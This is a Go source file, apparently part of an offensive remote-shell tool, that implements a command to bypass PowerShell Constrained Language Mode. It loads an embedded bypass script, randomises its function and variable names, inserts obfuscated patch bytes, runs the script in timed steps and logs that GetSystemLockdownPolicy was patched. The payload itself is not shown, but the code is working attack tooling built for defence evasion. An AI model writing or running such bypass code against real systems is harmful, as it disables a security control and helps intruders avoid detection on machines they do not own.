package shell

import (
	"context"
	_ "embed"
	"fmt"
	"math/rand"
	"os"
	"strings"
	"time"
)

//go:embed assets/bypass-clm.ps1.tmpl
var bypassCLMTemplate string

const bypassCLMFuncCount = 2
const bypassCLMVarCount = 16

func (sh *Shell) bypassCLM(ctx context.Context, sigs <-chan os.Signal) error {
	if sh.clmBypassed {
		if !sh.json && !sh.quiet {
			fmt.Fprintf(sh.out, "%s CLM is already bypassed in this runspace\n", sh.c.Blue("Info:"))
		}
		return nil
	}

	script := obfuscateBypass(bypassCLMTemplate, bypassCLMFuncCount, bypassCLMVarCount, rand.New(rand.NewSource(cryptoSeed())))
	script = strings.ReplaceAll(script, ">><CLM_STUB>><", obfuscateByteArray(clmPatchBytes, rand.New(rand.NewSource(cryptoSeed()))))
	steps := strings.Split(script, jumpMarker)

	if !sh.json && !sh.quiet {
		fmt.Fprintf(sh.out, "%s bypassing CLM in %d steps (~%s)...\n",
			sh.c.Blue("Info:"), len(steps), (time.Duration(len(steps)-1) * bypassStepPause).Round(time.Second))
	}

	if _, err := sh.runBypassSteps(ctx, sigs, steps,
		"^C (canceled part-way; CLM is NOT bypassed)", ""); err != nil {
		return err
	}

	sh.clmBypassed = true
	sh.log.Event("[bypass-clm] GetSystemLockdownPolicy patched")
	if !sh.json && !sh.quiet {
		fmt.Fprintf(sh.out, "%s CLM bypassed (FullLanguage)\n", sh.c.Blue("Info:"))
	}
	return nil
}
